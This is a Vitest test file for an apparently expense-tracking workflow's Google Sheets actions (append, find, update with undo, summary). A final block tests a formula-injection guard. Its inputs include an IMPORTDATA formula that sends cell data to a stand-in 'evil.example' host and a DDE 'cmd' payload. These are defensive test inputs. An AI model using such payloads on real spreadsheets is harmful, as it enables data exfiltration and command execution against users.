import type { sheets_v4 } from "googleapis";
import { describe, expect, it, vi } from "vitest";

import type { StepContext } from "@/lib/workflow/types";

const storeMocks = vi.hoisted(() => ({
  readSheetLink: vi.fn(),
  writeSheetLink: vi.fn(),
  readSheetRowCount: vi.fn(),
  writeSheetRowCount: vi.fn(),
}));

vi.mock("./store", () => storeMocks);

import {
  appendRowAction,
  findRowsAction,
  readSummaryAction,
  updateRowAction,
} from "./actions";

const LINK = {
  spreadsheetId: "ss-1",
  url: "https://docs.google.com/spreadsheets/d/ss-1/edit",
  sheetTitle: "Sheet1",
};

type SheetsMocks = {
  create: ReturnType<typeof vi.fn>;
  append: ReturnType<typeof vi.fn>;
  get: ReturnType<typeof vi.fn>;
  update: ReturnType<typeof vi.fn>;
  clear: ReturnType<typeof vi.fn>;
};

function sheetsHarness(): { sheets: sheets_v4.Sheets; mocks: SheetsMocks } {
  const mocks: SheetsMocks = {
    create: vi.fn(),
    append: vi.fn(),
    get: vi.fn(),
    update: vi.fn(),
    clear: vi.fn(),
  };
  const sheets = {
    spreadsheets: {
      create: mocks.create,
      values: {
        append: mocks.append,
        get: mocks.get,
        update: mocks.update,
        clear: mocks.clear,
      },
    },
  } as unknown as sheets_v4.Sheets;
  return { sheets, mocks };
}

function contextWith(sheets: sheets_v4.Sheets): StepContext {
  return {
    userId: "user-1",
    automationId: "auto-1",
    eventId: "event-1",
    getLlm: () => Promise.reject(new Error("no LLM in tests")),
    get: async <T,>(connection: string): Promise<T> => {
      if (connection !== "google") throw new Error("unexpected connection");
      return { sheets } as T;
    },
    now: () => new Date("2026-12-15T12:00:00Z"),
    dryRun: false,
  };
}

const HEADERS = ["Date", "Merchant", "Category", "Amount", "Currency", "Source", "Note"];

describe("sheets.append_row", () => {
  it("creates the spreadsheet with headers and stores the name -> id mapping", async () => {
    storeMocks.readSheetLink.mockResolvedValue(null);
    const { sheets, mocks } = sheetsHarness();
    mocks.create.mockResolvedValue({
      data: {
        spreadsheetId: "ss-1",
        spreadsheetUrl: LINK.url,
        sheets: [{ properties: { title: "Sheet1" } }],
      },
    });
    mocks.update.mockResolvedValue({ data: {} });
    mocks.append.mockResolvedValue({
      data: { updates: { updatedRange: "'Sheet1'!A2:G2" } },
    });

    const result = await appendRowAction.execute(
      {
        sheet: "Expenses",
        values: ["2026-12-15", "Swiggy", "Food", 349, "INR", "SMS", ""],
        headers: HEADERS,
      },
      contextWith(sheets),
    );

    expect(mocks.create).toHaveBeenCalledWith({
      requestBody: { properties: { title: "Expenses" } },
    });
    expect(mocks.update).toHaveBeenCalledWith({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!A1",
      valueInputOption: "USER_ENTERED",
      requestBody: { values: [HEADERS] },
    });
    expect(storeMocks.writeSheetLink).toHaveBeenCalledWith(
      "user-1",
      "Expenses",
      LINK,
    );
    expect(mocks.append).toHaveBeenCalledWith({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!A1",
      valueInputOption: "USER_ENTERED",
      insertDataOption: "INSERT_ROWS",
      requestBody: {
        values: [["2026-12-15", "Swiggy", "Food", 349, "INR", "SMS", ""]],
      },
    });
    expect(result.output).toEqual({
      spreadsheetId: "ss-1",
      url: LINK.url,
      rowNumber: 2,
    });
    expect(result.undoPayload).toEqual({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!A2:G2",
    });
  });

  it("defaults to the canonical expense headers when creating an Expenses sheet", async () => {
    storeMocks.readSheetLink.mockResolvedValue(null);
    const { sheets, mocks } = sheetsHarness();
    mocks.create.mockResolvedValue({
      data: {
        spreadsheetId: "ss-1",
        spreadsheetUrl: LINK.url,
        sheets: [{ properties: { title: "Sheet1" } }],
      },
    });
    mocks.update.mockResolvedValue({ data: {} });
    mocks.append.mockResolvedValue({
      data: { updates: { updatedRange: "'Sheet1'!A2:G2" } },
    });

    await appendRowAction.execute(
      { sheet: "Expenses", values: ["2026-12-15", "Swiggy", "Food", 349, "INR", "SMS", ""] },
      contextWith(sheets),
    );

    expect(mocks.update).toHaveBeenCalledWith(
      expect.objectContaining({
        requestBody: {
          values: [["Date", "Merchant", "Category", "Amount", "Currency", "Source", "Note"]],
        },
      }),
    );
  });

  it("reuses the mapping and undo clears the exact range", async () => {
    storeMocks.readSheetLink.mockResolvedValue(LINK);
    const { sheets, mocks } = sheetsHarness();
    mocks.append.mockResolvedValue({
      data: { updates: { updatedRange: "'Sheet1'!A5:G5" } },
    });

    const result = await appendRowAction.execute(
      { sheet: "Expenses", values: ["2026-12-16", "Uber", "Transport", 220] },
      contextWith(sheets),
    );

    expect(mocks.create).not.toHaveBeenCalled();
    expect(result.output.rowNumber).toBe(5);

    await appendRowAction.undo!(result.undoPayload!, contextWith(sheets));
    expect(mocks.clear).toHaveBeenCalledWith({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!A5:D5",
    });
  });
});

describe("sheets.find_rows", () => {
  it("returns matching rows keyed by header", async () => {
    storeMocks.readSheetLink.mockResolvedValue(LINK);
    const { sheets, mocks } = sheetsHarness();
    mocks.get.mockResolvedValue({
      data: {
        values: [
          ["Merchant", "Amount"],
          ["Swiggy", "349"],
          ["Uber", "220"],
        ],
      },
    });

    const result = await findRowsAction.execute(
      { sheet: "Expenses", column: "Merchant", equals: "Swiggy" },
      contextWith(sheets),
    );

    expect(result.output).toEqual({
      rows: [{ Merchant: "Swiggy", Amount: "349" }],
      count: 1,
    });
  });

  it("returns no rows when the spreadsheet was never created", async () => {
    storeMocks.readSheetLink.mockResolvedValue(null);
    const { sheets } = sheetsHarness();

    const result = await findRowsAction.execute(
      { sheet: "Expenses", column: "Merchant", equals: "Swiggy" },
      contextWith(sheets),
    );

    expect(result.output).toEqual({ rows: [], count: 0 });
  });
});

describe("sheets.update_row", () => {
  it("updates the matching row and undo restores the previous values", async () => {
    storeMocks.readSheetLink.mockResolvedValue(LINK);
    const { sheets, mocks } = sheetsHarness();
    mocks.get.mockResolvedValue({
      data: {
        values: [
          ["Merchant", "Category", "Amount", "Note"],
          ["Swiggy", "Food", "349", ""],
          ["Uber", "Transport", "220", ""],
        ],
      },
    });
    mocks.update.mockResolvedValue({ data: {} });

    const result = await updateRowAction.execute(
      {
        sheet: "Expenses",
        match: { column: "Merchant", equals: "Uber" },
        set: { Category: "Travel", Note: "airport" },
      },
      contextWith(sheets),
    );

    expect(result.output).toEqual({
      spreadsheetId: "ss-1",
      url: LINK.url,
      rowNumber: 3,
      updated: true,
    });
    // Columns B..D of row 3 are rewritten together (contiguous span).
    expect(mocks.update).toHaveBeenLastCalledWith({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!B3:D3",
      valueInputOption: "USER_ENTERED",
      requestBody: { values: [["Travel", "220", "airport"]] },
    });

    await updateRowAction.undo!(result.undoPayload!, contextWith(sheets));
    expect(mocks.update).toHaveBeenLastCalledWith({
      spreadsheetId: "ss-1",
      range: "'Sheet1'!B3:D3",
      valueInputOption: "USER_ENTERED",
      requestBody: { values: [["Transport", "220", ""]] },
    });
  });

  it("is a no-op when no row matches", async () => {
    storeMocks.readSheetLink.mockResolvedValue(LINK);
    const { sheets, mocks } = sheetsHarness();
    mocks.get.mockResolvedValue({
      data: { values: [["Merchant"], ["Swiggy"]] },
    });

    const result = await updateRowAction.execute(
      {
        sheet: "Expenses",
        match: { column: "Merchant", equals: "Zomato" },
        set: { Note: "x" },
      },
      contextWith(sheets),
    );

    expect(result.output.updated).toBe(false);
    expect(result.undoPayload).toEqual({ noop: true });
    expect(mocks.update).not.toHaveBeenCalled();
  });
});

describe("sheets.read_summary", () => {
  it("filters by a date prefix and sums currency-formatted amounts by category", async () => {
    storeMocks.readSheetLink.mockResolvedValue(LINK);
    const { sheets, mocks } = sheetsHarness();
    mocks.get.mockResolvedValue({
      data: {
        values: [
          ["Date", "Merchant", "Category", "Amount"],
          ["2026-12-01", "Swiggy", "Food", "₹1,299.50"],
          ["2026-12-02", "BigBasket", "Groceries", "INR 499"],
          ["2026-12-03", "Uber", "Transport", "220.5"],
          ["2026-11-30", "Old", "Food", "999"],
        ],
      },
    });

    const result = await readSummaryAction.execute(
      {
        sheet: "Expenses",
        groupBy: "Category",
        sum: "Amount",
        filterColumn: "Date",
        filterPrefix: "2026-12",
      },
      contextWith(sheets),
    );

    expect(result.output.totals).toEqual([
      { key: "Food", total: 1299.5 },
      { key: "Groceries", total: 499 },
      { key: "Transport", total: 220.5 },
    ]);
    expect(result.output.grandTotal).toBeCloseTo(2019);
  });
});

describe("formula-injection guard (toSafeCell)", () => {
  it("neutralises strings that Sheets would treat as formulas", async () => {
    const { toSafeCell } = await import("./api");
    expect(toSafeCell('=IMPORTDATA("https://evil.example/?"&A1)')).toBe(
      `'=IMPORTDATA("https://evil.example/?"&A1)`,
    );
    expect(toSafeCell("+HYPERLINK(\"x\")")).toBe(`'+HYPERLINK("x")`);
    expect(toSafeCell("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(toSafeCell("-cmd|' /C calc'!A0")).toBe("'-cmd|' /C calc'!A0");
    expect(toSafeCell("\t=1+1")).toBe("'\t=1+1");
  });

  it("leaves numbers, plain text and nulls usable", async () => {
    const { toSafeCell } = await import("./api");
    expect(toSafeCell("-499")).toBe("-499");
    expect(toSafeCell("+1,299.50")).toBe("+1,299.50");
    expect(toSafeCell(349)).toBe(349);
    expect(toSafeCell(true)).toBe(true);
    expect(toSafeCell("Swiggy")).toBe("Swiggy");
    expect(toSafeCell("₹1,299")).toBe("₹1,299");
    expect(toSafeCell(null)).toBe("");
  });
});
